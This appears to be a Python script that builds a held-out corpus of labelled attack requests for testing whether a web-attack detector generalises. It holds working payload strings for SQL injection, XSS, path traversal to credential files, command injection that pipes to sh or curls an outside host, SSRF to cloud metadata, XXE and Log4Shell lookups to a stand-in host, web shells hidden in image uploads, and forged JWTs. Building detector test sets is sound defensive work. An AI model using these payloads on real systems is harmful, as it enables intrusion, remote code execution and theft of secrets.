#!/usr/bin/env python3
"""Generate an unseen-payload corpus for overfitting checks.

Every payload family here uses strings that do not appear in the training
corpus (`attack_corpus.py` + `disguised_corpus.py`).  The request shape is the
same, so a model that generalises the *attack structure* should still catch
them; a model that memorised training strings will not.

Usage:
  python3 scripts/unseen_corpus.py --out /tmp/corpus_unseen.json
"""

from __future__ import annotations

import argparse
import base64
import json
import urllib.parse
from pathlib import Path

UAS = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
]


def headers(index: int, extra: dict[str, str] | None = None) -> dict[str, str]:
    base = {
        "User-Agent": UAS[index % len(UAS)],
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "ko-KR,ko;q=0.9,en;q=0.8",
        "Origin": "https://app.example.com",
        "Referer": "https://app.example.com/console",
        "X-Requested-With": "XMLHttpRequest",
    }
    if extra:
        base.update(extra)
    return base


def b64(value: str) -> str:
    return base64.b64encode(value.encode()).decode()


def pct(value: str) -> str:
    return urllib.parse.quote(value, safe="")


def item(index: int, category: str, method: str, path: str, *, query=None, body=None, ctype=None, extra_headers=None) -> dict:
    return {
        "id": f"unseen-{category}-{index:03d}",
        "source": "unseen",
        "category": category,
        "label": "attack",
        "split": "heldout",
        "method": method,
        "path": path,
        "query": query,
        "headers": headers(index, extra_headers),
        "body": body,
        "content_type": ctype,
    }


def build() -> list[dict]:
    rows: list[dict] = []
    per = 50

    sqli = [
        "guest'||(SELECT 'a' FROM dual)--",
        "1) OR (SELECT 1) IS NOT NULL--",
        "1' AND 3*2=6 AND 'x'='x",
        "1' HAVING 1=1--",
        "1' OR NOT 1=2--",
        "1' AND ASCII('A')=65--",
        "1' OR 2>1 LIMIT 1--",
        "1' ; SELECT pg_sleep(3)--",
        "1' AND (SELECT 1 FROM pg_catalog.pg_user LIMIT 1)=1--",
        "1' UNION DISTINCT SELECT 1,2--",
    ]
    for i in range(per):
        payload = sqli[i % len(sqli)]
        if i % 3 == 0:
            body = json.dumps({"username": f"buyer{i}", "q": payload}, ensure_ascii=False)
        elif i % 3 == 1:
            body = json.dumps({"search": {"term": b64(payload), "encoding": "b64"}}, ensure_ascii=False)
        else:
            body = json.dumps({"filter": pct(payload)}, ensure_ascii=False)
        rows.append(item(i, "unseen_sqli", "POST", "/api/catalog/filter", body=body, ctype="application/json"))

    xss = [
        "<dialog open ontoggle=alert(9)>",
        "<svg><use href=#x onload=alert(9)></use></svg>",
        "<video poster=javascript:alert(9)>",
        "<template><img src=x onerror=alert(9)></template>",
        "<keygen autofocus onfocus=alert(9)>",
        "<marquee onstart=alert(9)>",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCg5KTwvc2NyaXB0Pg==\">p</a>",
        "<svg><animate attributeName=x onbegin=alert(9)>",
        "<math><annotation-xml encoding=\"text/html\"><script>alert(9)</script></annotation-xml></math>",
        "<img src=x onpointerover=alert(9)>",
    ]
    for i in range(per):
        payload = xss[i % len(xss)]
        body = json.dumps({"name": f"user{i}", "bio": f"<p>소개</p>{payload}"}, ensure_ascii=False)
        rows.append(item(i, "unseen_xss", "POST", "/api/profile/update", body=body, ctype="application/json"))

    traversal = [
        "..;/..;/..;/etc/passwd",
        "..%c0%ae..%c0%ae/etc/passwd",
        "%2e%2e/%2e%2e/%2e%2e/etc/hosts",
        "....//....//etc/shadow",
        "..\\..\\..\\boot.ini",
        "/var/www/html/../.env.local",
        "../../../home/app/.npmrc",
        "/proc/self/root/etc/passwd",
        "..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts",
        "file:///etc/os-release",
    ]
    for i in range(per):
        payload = traversal[i % len(traversal)]
        if i % 2 == 0:
            body = json.dumps({"attachment": {"name": f"file{i}", "path": payload}}, ensure_ascii=False)
            rows.append(item(i, "unseen_traversal", "POST", "/api/storage/link", body=body, ctype="application/json"))
        else:
            rows.append(item(i, "unseen_traversal", "GET", "/api/storage/open", query=urllib.parse.urlencode({"p": payload})))

    cmdi = [
        "cdn.example.com;{cat,/etc/hostname}",
        "cdn.example.com${IFS}whoami",
        "cdn.example.com|$({printf,id})",
        "cdn.example.com;id${IFS}",
        "cdn.example.com`expr 1 + 1`",
        "cdn.example.com;echo${IFS}d2hvYW1p|base64${IFS}-d|sh",
        "cdn.example.com%0aid",
        "cdn.example.com;kill -0 1",
        "cdn.example.com&ping -n 2 127.0.0.1",
        "cdn.example.com;curl${IFS}http://198.51.100.7/a",
    ]
    for i in range(per):
        body = json.dumps({"target": cmdi[i % len(cmdi)], "record": "A", "ttl": 60}, ensure_ascii=False)
        rows.append(item(i, "unseen_cmdi", "POST", "/api/network/dnscheck", body=body, ctype="application/json"))

    ssrf = [
        "http://[::ffff:127.0.0.1]/",
        "http://127.0.0.2:9200/",
        "http://0/",
        "http://①②⑦.⓪.⓪.①/",
        "http://127.0.0.1@198.51.100.9/",
        "http://169.254.169.254.nip.io/latest/meta-data/",
        "http://metadata.google.internal./computeMetadata/v1/",
        "http://10.0.0.1:8081/actuator/env",
        "http://192.168.1.1/",
        "http://127.0.0.1:9090/metrics",
    ]
    for i in range(per):
        body = json.dumps({"imageUrl": ssrf[i % len(ssrf)], "width": 200}, ensure_ascii=False)
        rows.append(item(i, "unseen_ssrf", "POST", "/api/media/ingest", body=body, ctype="application/json"))

    xxe = [
        "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/issue\">]><x>&e;</x>",
        "<svg xmlns=\"http://www.w3.org/2000/svg\"><text>&xxe;</text></svg>",
        "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY % p SYSTEM \"http://198.51.100.7/p.dtd\">%p;]><x/>",
        "<x xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"file:///etc/hostname\"/></x>",
        "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"php://filter/resource=/etc/mtab\">]><x>&e;</x>",
        "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///proc/version\">]><x a=\"&e;\"/>",
    ]
    for i in range(per):
        body = xxe[i % len(xxe)]
        rows.append(item(i, "unseen_xxe", "POST", "/api/import/feed", body=body, ctype="application/xml"))

    ssti = [
        "{{request|attr('application')}}",
        "{{''['__class__']['__mro__']}}",
        "{% set x = 'abc' %}{{ x|upper }}",
        "#{T(java.lang.Runtime).getRuntime()}",
        "@java.lang.Runtime@getRuntime().exec('id')",
        "${T(org.apache.commons.io.IOUtils).toString()}",
        "{{ (1).__class__.__base__.__subclasses__() }}",
        "<%= `id` %>",
        "{{range(1,10)}}",
        "${7*7}${7*7}",
    ]
    for i in range(per):
        body = json.dumps({"template": "welcome", "message": f"안녕하세요 {ssti[i % len(ssti)]}"}, ensure_ascii=False)
        rows.append(item(i, "unseen_ssti", "POST", "/api/messages/render", body=body, ctype="application/json"))

    ldap = [
        "*)(cn=*)(|(cn=*",
        "\\2a\\29\\28cn=\\2a",
        "admin)(|(userPassword=a*))",
        "*)(objectclass=person",
        "x)(&(cn=x)(|(sn=*))",
    ]
    for i in range(per):
        body = json.dumps({"account": ldap[i % len(ldap)], "secret": "Passw0rd!"}, ensure_ascii=False)
        rows.append(item(i, "unseen_ldap", "POST", "/api/directory/auth", body=body, ctype="application/json"))

    nosql = [
        '{"$not": {"$eq": ""}}',
        '{"$elemMatch": {"$gt": ""}}',
        '{"$exists": false}',
        '{"$type": "string"}',
        '{"$mod": [2, 0]}',
    ]
    for i in range(per):
        body = json.dumps({"account": f"user{i}@example.com", "secret": json.loads(nosql[i % len(nosql)])}, ensure_ascii=False)
        rows.append(item(i, "unseen_nosql", "POST", "/api/directory/login", body=body, ctype="application/json"))

    jndi = [
        "${jndi:ldap://198.51.100.7:1389/b}",
        "${${env:BAR:-j}ndi:ldap://198.51.100.7/b}",
        "${jndi:ldap://127.0.0.1:389/b}",
        "${${lower:j}${lower:n}di:rmi://198.51.100.7/b}",
        "${jndi:dns://198.51.100.7/b}",
    ]
    for i in range(per):
        header_name = ["User-Agent", "X-Client-Version", "Referer"][i % 3]
        rows.append(item(i, "unseen_log4shell", "GET", f"/api/catalog?page={i % 4}",
                         extra_headers={header_name: f"1.0 {jndi[i % len(jndi)]}"}))

    crlf = [
        "%0d%0a%20Set-Cookie:%20x=1",
        "%E5%98%8A%E5%98%8DX-Bad:%201",
        "%u000d%u000aX-Bad:%201",
        "%0d%0aLocation:%20//198.51.100.7",
    ]
    for i in range(per):
        rows.append(item(i, "unseen_crlf", "GET", "/api/session/ping",
                         query=urllib.parse.urlencode({"state": f"s{i}" + crlf[i % len(crlf)]})))

    redirect = [
        "////198.51.100.7",
        "https://app.example.com%2f@198.51.100.7",
        "//198.51.100.7\t/",
        "https://198.51.100.7%E3%80%82example.com",
        "\\/\\/198.51.100.7",
    ]
    for i in range(per):
        rows.append(item(i, "unseen_open_redirect", "GET", "/api/oauth/return",
                         query=urllib.parse.urlencode({"returnTo": redirect[i % len(redirect)], "nonce": f"n{i}"})))

    deser = [
        'O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}',
        "rO0ABXNyABlqYXZhLnV0aWwuSGFzaE1hcAAAAAAAAAABAwAAeHB4",
        "gASVJwAAAAAAAACMBnN1YnByb2Nlc3OUjAVQb3BlbpSTlIwCaWSUhZRSlC4=",
        "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\"http://198.51.100.7/\"]]]]",
        "BAh7BiIKZmxhc2hJQzonQWN0aW9uQ29udHJvbGxlcjo6Rmxhc2g6OkZsYXNoSGFzaHsABjoKQHVzZWR7AA==-",
        '{"@class":"java.lang.ProcessBuilder","command":["sh","-c","id"]}',
    ]
    for i in range(per):
        rows.append(item(i, "unseen_deserialization", "POST", "/api/session/restore",
                         body=json.dumps({"state": deser[i % len(deser)]}, ensure_ascii=False),
                         ctype="application/json"))

    shell = [
        "<?php include $_GET['f']; ?>",
        "<?php echo shell_exec($_REQUEST['q']); ?>",
        "GIF89a<?=`id`?>",
        "<% if (request.getParameter(\"c\") != null) { Runtime.getRuntime().exec(request.getParameter(\"c\")); } %>",
        "<% eval request(\"cmd\") %>",
        "<?php $f=$_POST['f']; include($f); ?>",
    ]
    for i in range(per):
        boundary = f"----Unseen{i:014x}"
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="upload"; filename="pic{i}.png"\r\n'
            "Content-Type: image/png\r\n\r\n"
            "PNG\r\n\x1a\n" + shell[i % len(shell)] + "\r\n"
            f"--{boundary}--\r\n"
        )
        rows.append(item(i, "unseen_webshell", "POST", "/api/media/upload", body=body,
                         ctype=f"multipart/form-data; boundary={boundary}"))

    proto = [
        '{"__proto__.isAdmin": true}',
        '{"constructor[prototype][role]": "admin"}',
        '{"__proto__": {"canDelete": true}}',
        '{"a": {"constructor": {"prototype": {"x": 1}}}}',
    ]
    for i in range(per):
        body = json.dumps({"display": {"theme": "dark"}, "prefs": json.loads(proto[i % len(proto)])}, ensure_ascii=False)
        rows.append(item(i, "unseen_prototype", "POST", "/api/account/prefs", body=body, ctype="application/json"))

    gql = [
        'query { account(id: "1 AND 1=1") { name } }',
        'query { __type(name: "Account") { fields { name } } }',
        'query { a: account(id:"1") { id } b: account(id:"2") { id } c: account(id:"3") { id } }',
        'mutation { rename(input:{name:"<img src=x onerror=alert(1)>"}) { ok } }',
        'query { file(path: "/etc/hostname") { content } }',
    ]
    for i in range(per):
        rows.append(item(i, "unseen_graphql", "POST", "/api/gql",
                         body=json.dumps({"query": gql[i % len(gql)]}, ensure_ascii=False),
                         ctype="application/json"))

    jwt_tokens = []
    for i in range(5):
        seg = lambda obj: base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).decode().rstrip("=")
        jwt_tokens.append(seg({"alg": ["none", "HS256", "HS256", "none", "RS256"][i], "typ": "JWT"}) + "." +
                          seg({"sub": str(900 + i), "role": "admin", "isAdmin": True}) + ".c2ln")

    for i in range(per):
        token = jwt_tokens[i % len(jwt_tokens)]
        if i % 2 == 0:
            rows.append(item(i, "unseen_jwt", "GET", "/api/account/settings",
                             extra_headers={"Authorization": f"Bearer {token}"}))
        else:
            rows.append(item(i, "unseen_jwt", "POST", "/api/account/refresh",
                             body=json.dumps({"refreshToken": token}), ctype="application/json"))

    for i in range(per):
        if i % 2 == 0:
            rows.append(item(i, "unseen_hpp", "GET", "/api/orders",
                             query=f"status=open&status={pct('x')}%27%20OR%201=1--&page=1"))
        else:
            body = '{"quantity":1,"quantity":-1,"price":0,"price":"0.01"}'
            rows.append(item(i, "unseen_hpp", "POST", "/api/cart/quote", body=body, ctype="application/json"))

    for i in range(per):
        rows.append(item(i, "unseen_host_header", "GET", "/api/account/recover",
                         query=f"email=user{i}%40example.com",
                         extra_headers={"X-Forwarded-Host": "198.51.100.7" if i % 2 == 0 else "app.example.com.198.51.100.7"}))

    paths = ["/.env.local", "/.git/HEAD", "/backup.zip", "/config.json", "/server-info",
             "/.htpasswd", "/composer.lock", "/package-lock.json", "/.terraform/terraform.tfstate", "/logs/access.log"]
    for i in range(per):
        rows.append(item(i, "unseen_sensitive_path", "GET", paths[i % len(paths)]))

    unicode_payloads = [
        "<scr\u200dipt>alert(1)</scr\u200dipt>",
        "＇ ＯＲ １＝１－－",
        "＜ｓｖｇ／ｏｎｌｏａｄ＝alert(1)＞",
        ".\u200b.\u200b/\u200b.\u200b/etc/hostname",
        "\u202ealert(1)\u202c",
    ]
    for i in range(per):
        rows.append(item(i, "unseen_unicode", "GET", "/api/search",
                         query=urllib.parse.urlencode({"term": unicode_payloads[i % len(unicode_payloads)]})))

    bombs = [
        '<!DOCTYPE b [<!ENTITY a "x"><!ENTITY b "&a;&a;&a;&a;&a;&a;">]><b>&b;</b>',
        '<?xml version="1.0"?><!DOCTYPE b [<!ENTITY % a "<!ENTITY &#37; b SYSTEM \'http://198.51.100.7/x\'>">%a;%b;]><b/>',
    ]
    for i in range(per):
        rows.append(item(i, "unseen_xml_bomb", "POST", "/api/import/xml",
                         body='<?xml version="1.0"?>' + bombs[i % len(bombs)],
                         ctype="application/xml"))

    jsoninj = [
        '{"note":"hello","amount":1,"amount":-99,"currency":"KRW"}',
        '{"query":{"$where":"this.balance>0"},"limit":10}',
        '{"sort":"createdAt desc, (select 1)","page":2}',
        '{"redirect":"http://127.0.0.1:8500/v1/status"}',
    ]
    for i in range(per):
        rows.append(item(i, "unseen_json_injection", "POST", "/api/ledger/query",
                         body=jsoninj[i % len(jsoninj)], ctype="application/json"))

    return rows


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", required=True)
    args = parser.parse_args()
    rows = build()
    Path(args.out).write_text(json.dumps(rows, ensure_ascii=False, indent=1), encoding="utf-8")
    categories = sorted({row["category"] for row in rows})
    print(f"wrote {args.out}: {len(rows)} requests, {len(categories)} categories")


if __name__ == "__main__":
    main()
